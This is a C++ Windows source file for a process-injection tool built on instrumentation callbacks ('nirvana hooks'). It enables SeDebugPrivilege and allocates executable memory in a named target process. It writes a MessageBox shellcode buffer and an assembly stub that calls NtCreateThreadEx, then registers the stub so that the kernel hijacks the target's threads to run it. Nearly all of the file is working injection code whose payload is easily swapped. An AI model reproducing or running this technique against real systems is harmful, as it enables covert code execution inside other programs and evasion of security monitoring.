// idk why they call instrumentaion callbacks "nirvana hooks" lol
// basically kernel saves our func within EPROCESS, upon returning from syscall to user mode
// the thread jumps and hijacks to run our function isnetad of returning to where it lefts off 
// SOOO kernel hijacks the thread for us 

#include "Header.h"

// avoid infinite recursion, using local thread - payload and what asm calls
thread_local bool CallBack_g = false;
static bool g_ThreadExecuted = false;

unsigned char buf[] = {
	0xfc, 0x48, 0x81, 0xe4, 0xf0, 0xff, 0xff, 0xff, 0xe8, 0xcc, 0x00, 0x00, 0x00, 0x41,
	0x51, 0x41, 0x50, 0x52, 0x51, 0x48, 0x31, 0xd2, 0x56, 0x65, 0x48, 0x8b, 0x52, 0x60,
	0x48, 0x8b, 0x52, 0x18, 0x48, 0x8b, 0x52, 0x20, 0x48, 0x0f, 0xb7, 0x4a, 0x48, 0x41,
	0xb9, 0xff, 0xd1, 0xba, 0x0c, 0x48, 0x8b, 0x72, 0x50, 0x48, 0x31, 0xc0, 0xac, 0x3c,
	0x61, 0x7c, 0x02, 0x2c, 0x20, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0xe2, 0xed,
	0x52, 0x41, 0x51, 0x48, 0x8b, 0x52, 0x20, 0x8b, 0x42, 0x3c, 0x48, 0x01, 0xd0, 0x66,
	0x81, 0x78, 0x18, 0x0b, 0x02, 0x0f, 0x85, 0x6f, 0x00, 0x00, 0x00, 0x8b, 0x80, 0x88,
	0x00, 0x00, 0x00, 0x48, 0x85, 0xc0, 0x74, 0x64, 0x48, 0x01, 0xd0, 0x50, 0x8b, 0x48,
	0x18, 0x44, 0x8b, 0x40, 0x20, 0x49, 0x01, 0xd0, 0xe3, 0x53, 0x44, 0x8b, 0x4c, 0x24,
	0x08, 0x48, 0xff, 0xc9, 0x41, 0x8b, 0x34, 0x88, 0x48, 0x01, 0xd6, 0x48, 0x31, 0xc0,
	0x41, 0xc1, 0xc9, 0x0d, 0xac, 0x41, 0x01, 0xc1, 0x38, 0xe0, 0x75, 0xf1, 0x45, 0x39,
	0xd1, 0x75, 0xdb, 0x58, 0x44, 0x8b, 0x40, 0x24, 0x49, 0x01, 0xd0, 0x66, 0x41, 0x8b,
	0x0c, 0x48, 0x44, 0x8b, 0x40, 0x1c, 0x49, 0x01, 0xd0, 0x41, 0x8b, 0x04, 0x88, 0x41,
	0x58, 0x41, 0x58, 0x5e, 0x48, 0x01, 0xd0, 0x59, 0x5a, 0x41, 0x58, 0x41, 0x59, 0x41,
	0x5a, 0x48, 0x83, 0xec, 0x20, 0x41, 0x52, 0xff, 0xe0, 0x58, 0x41, 0x59, 0x5a, 0x48,
	0x8b, 0x12, 0xe9, 0x4b, 0xff, 0xff, 0xff, 0x5d, 0xe8, 0x0b, 0x00, 0x00, 0x00, 0x75,
	0x73, 0x65, 0x72, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00, 0x59, 0x41, 0xba, 0xd0,
	0xee, 0x89, 0x28, 0xff, 0xd5, 0x49, 0xc7, 0xc1, 0x00, 0x00, 0x00, 0x00, 0xe8, 0x1e,
	0x00, 0x00, 0x00, 0x61, 0x72, 0x65, 0x20, 0x79, 0x6f, 0x75, 0x20, 0x72, 0x65, 0x61,
	0x64, 0x79, 0x20, 0x74, 0x6f, 0x20, 0x62, 0x65, 0x20, 0x75, 0x6e, 0x70, 0x6c, 0x75,
	0x67, 0x67, 0x65, 0x64, 0x00, 0x5a, 0xe8, 0x0b, 0x00, 0x00, 0x00, 0x4d, 0x65, 0x73,
	0x73, 0x61, 0x67, 0x65, 0x42, 0x6f, 0x78, 0x00, 0x41, 0x58, 0x48, 0x31, 0xc9, 0x41,
	0xba, 0xa2, 0xdc, 0x84, 0x5e, 0xff, 0xd5, 0xbb, 0x3f, 0x51, 0x4b, 0xee, 0x41, 0xba,
	0x05, 0xc9, 0xde, 0x81, 0xff, 0xd5, 0x48, 0x83, 0xc4, 0x28, 0x3c, 0x06, 0x7c, 0x0a,
	0x80, 0xfb, 0xe0, 0x75, 0x05, 0xbb, 0x5d, 0x2b, 0x47, 0xf5, 0x6a, 0x00, 0x59, 0x41,
	0x89, 0xda, 0xff, 0xd5
};

// unsigned char buf[] = {0xC3};
// compile the asm to obj file 
unsigned char asm_NtcreateThreadEx[] = {
	0x48, 0xBA, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, // mov rdx, 11...
	0x80, 0x3A, 0x00,                                           // cmp byte [rdx], 0
	0x74, 0x02,                                                 // je Execute_payload
	0xEB, 0x64,                                                 // jmp restore_Execution
	// Execute_payload:
	0xC6, 0x02, 0x01,                                           // mov byte [rdx], 1
	0x9C,                                                       // pushfq
	0x50,                                                       // push rax
	0x51,                                                       // push rcx
	0x52,                                                       // push rdx
	0x41, 0x50,                                                 // push r8
	0x41, 0x51,                                                 // push r9
	0x41, 0x52,                                                 // push r10
	0x41, 0x53,                                                 // push r11
	0x48, 0xB9, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, // mov rcx, 44...
	0x48, 0x33, 0xD2,                                           // xor rdx, rdx
	0xBA, 0xFF, 0xFF, 0x1F, 0x00,                               // mov edx, 1FFFFFh
	0x4D, 0x33, 0xC0,                                           // xor r8, r8
	0x49, 0xC7, 0xC1, 0xFF, 0xFF, 0xFF, 0xFF,                   // mov r9, -1
	0x6A, 0x00,                                                 // push 0 (Dummy/Alignment)
	0x6A, 0x00,                                                 // push 0 (Arg 11)
	0x6A, 0x00,                                                 // push 0 (Arg 10)
	0x6A, 0x00,                                                 // push 0 (Arg 9)
	0x6A, 0x00,                                                 // push 0 (Arg 8)
	0x6A, 0x00,                                                 // push 0 (Arg 7)
	0x6A, 0x00,                                                 // push 0 (Arg 6)
	0x48, 0xB8, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, // mov rax, 22...
	0x50,                                                       // push rax (Arg 5)
	0x48, 0x83, 0xEC, 0x28,                                     // sub rsp, 28h
	0x48, 0xB8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, // mov rax, 33...
	0xFF, 0xD0,                                                 // call rax
	0x48, 0x83, 0xC4, 0x68,                                     // add rsp, 68h
	0x41, 0x5B,                                                 // pop r11
	0x41, 0x5A,                                                 // pop r10
	0x41, 0x59,                                                 // pop r9
	0x41, 0x58,                                                 // pop r8
	0x5A,                                                       // pop rdx
	0x59,                                                       // pop rcx
	0x58,                                                       // pop rax
	0x9D,                                                       // popfq
	// restore_Execution:
	0x41, 0xFF, 0xE2                                            // jmp r10
};

BOOL InstrumentationCallback(HANDLE hProcess) {

	NTSTATUS Status = NULL;


	// ALLOCATIONS
	LPVOID remoteFlag = VirtualAllocEx(hProcess, NULL, 1, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	LPVOID remoteHandle = VirtualAllocEx(hProcess, NULL, sizeof(HANDLE), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	LPVOID remoteshellcode = VirtualAllocEx(hProcess, NULL, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	LPVOID remoteAsm = VirtualAllocEx(hProcess, NULL, sizeof(asm_NtcreateThreadEx), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

	printf("[!] Allocating done for remote process ...\n");
	printf("\t remote flag is at address [ 0x%p ] \n", remoteFlag);
	printf("\t remote handle is at address [ 0x%p ] \n", remoteHandle);
	printf("\t remote shellcode is at address [ 0x%p ] \n", remoteshellcode);
	printf("\t remote ASM code is at address [ 0x%p ] \n", remoteAsm);
	printf("[#] Press <Enter> to write process memory ...");
	(void)getchar();

	// write shellcode
	WriteProcessMemory(hProcess, remoteshellcode, buf, sizeof(buf), NULL);

	// resolve fun
	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	LPVOID localNtCreateThreadEx = GetProcAddress(hNtdll, "NtCreateThreadEx");
	DWORD_PTR offset = (DWORD_PTR)localNtCreateThreadEx - (DWORD_PTR)(hNtdll);
	printf("[*] Local NtCreateThreadEx offset:  0x%llX \n", (uint64_t)offset);


	uint64_t ntdllBase = GetNtdllbase(hProcess);
	printf("[*] remote NtCreateThreadEx base:  0x%llX \n", ntdllBase);
	// calculate where the function lives inside notepad mem
	// exmaple NTDLL NtCreateThreadEx will be loaded excalt 0xABC00 offset
	uint64_t remoteCreatethreadEx = ntdllBase + offset;
	printf("[*] calulcated remote NtCreateThreadEx offset:  0x%llX \n", (uint64_t)remoteCreatethreadEx);

	// offsets for each pattern
	int offset11 = findpattern(asm_NtcreateThreadEx, sizeof(asm_NtcreateThreadEx), 0x11);
	int offset22 = findpattern(asm_NtcreateThreadEx, sizeof(asm_NtcreateThreadEx), 0x22);
	int offset33 = findpattern(asm_NtcreateThreadEx, sizeof(asm_NtcreateThreadEx), 0x33); // func addr (3333333333333333h patch)
	int offset44 = findpattern(asm_NtcreateThreadEx, sizeof(asm_NtcreateThreadEx), 0x44);

	// check return value
	if (offset11 == -1 || offset22 == -1 || offset33 == -1 || offset44 == -1) {
		printf("[!] Unable to find pattern \n");
		return FALSE;
	}

	// cast
	uint64_t flagaddr = (uint64_t)remoteFlag;
	uint64_t shellcodeaddr = (uint64_t)remoteshellcode;
	uint64_t ntcreatethreadex_addr = remoteCreatethreadEx;
	uint64_t handleaddr = (uint64_t)remoteHandle;

	// copy :p and patch the actual addresses
	memcpy(&asm_NtcreateThreadEx[offset11], &flagaddr, 8);
	memcpy(&asm_NtcreateThreadEx[offset22], &shellcodeaddr, 8);
	memcpy(&asm_NtcreateThreadEx[offset33], &ntcreatethreadex_addr, 8);
	memcpy(&asm_NtcreateThreadEx[offset44], &handleaddr, 8);

	// write full payload 
	WriteProcessMemory(hProcess, remoteAsm, asm_NtcreateThreadEx, sizeof(asm_NtcreateThreadEx), NULL);

	auto NtSetInformationProcess = reinterpret_cast<pfNtSetInformationProcess>(GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtSetInformationProcess"));
	if (!NtSetInformationProcess) {
		printf("[!] NtSetInformationProcess failed with error %d \n", GetLastError());
		return FALSE;
	}


	PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION hInfo = { 0 };
	hInfo.Version = 0; // 0 for x64
	hInfo.Reserved = 0;
	hInfo.Callback = remoteAsm; // ur remote payload

	// now setting for the thread that running
	Status = NtSetInformationProcess(hProcess, 0x28, &hInfo, sizeof(hInfo));
	if (Status != 0) {
		printf("[!] NtSetInformationProcess failed with error 0x%X \n", Status);
		return FALSE;
	}

	printf("[+] Callback Registered successfully \n");
	printf("[#] Press <Enter> to run insteuemntation callback ...");
	
	Sleep(10000); // wait for notepad or idk ur target proc to make syscall

	CloseHandle(hProcess);
	return TRUE;
}



BOOL Privileges() {

	HANDLE hProcess = GetCurrentProcess();
	HANDLE hToken = NULL;
	LUID luid;
	TOKEN_PRIVILEGES TokenPriv = { 0 };

	// open current process token 
	if (!OpenProcessToken(hProcess, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
		CloseHandle(hToken);
		printf("[!] OpenProcessToken failed with error %d \n", GetLastError());
		return FALSE;
	}
	// specify privilege name 
	if (!LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) {
		CloseHandle(hToken);
		printf("[!] LookupPrivilegeValue failed with error %d \n", GetLastError());
		return FALSE;
	}
	
	TokenPriv.PrivilegeCount = 1;
	TokenPriv.Privileges[0].Luid = luid;
	TokenPriv.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	if (!AdjustTokenPrivileges(hToken, FALSE, &TokenPriv, sizeof(TokenPriv), NULL, NULL)) {
		printf("[!] AdjustTokenPrivileges failed with error %d \n", GetLastError());
		CloseHandle(hToken);
		return FALSE;
	}

	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED) {
		printf("[!] The token does not have the specified privileges. Run as admin \n");
		CloseHandle(hToken);
		return FALSE;
	}

	CloseHandle(hToken);
	return TRUE;
}



int wmain(int argc, wchar_t* argv[]) {

	if (argc != 2) {
		printf("[!] Usage: ./ InstrumentationCallbackInjection <process.exe> \n");
		return 0;
	}

	HANDLE hProcess = NULL;

	if (!Privileges()) {
		printf("[!] You are Not admin \n");
		return 1;
	}

	printf("[*] Opening Process %ls handle \n", argv[1]);
	if (!GetProcessIdHandle(argv[1], &hProcess)) {
		printf("[!] GetProcessIdHandle Failed with %lu \n", GetLastError());
		return FALSE;
	}

	printf("[+] Process ID is [ %d ] \n", GetProcessId(hProcess));
	printf("[#] Press <Enter> to allocate remote address ...");
	(void)getchar();
	
	if (!InstrumentationCallback(hProcess)) {
		printf("[!] InstrumentationCallback failed with error %d \n", GetLastError());
		return FALSE;
	}


	printf("[*] Press <Enter> to exist...");
	(void)getchar();
	// unregistered 
	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	pfNtSetInformationProcess NtSetInformationProcess = (pfNtSetInformationProcess)GetProcAddress(hNtdll, "NtSetInformationProcess");
	if (!NtSetInformationProcess) {
		printf("[!] NtSetInformationProcess failed with error %d \n", GetLastError());
		return FALSE;
	}


	PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION hInfo = { 0 };
	hInfo.Callback = NULL;
	NtSetInformationProcess(GetCurrentProcess(), 0x28, &hInfo, sizeof(hInfo));

	CloseHandle(hProcess);
	return 0;
}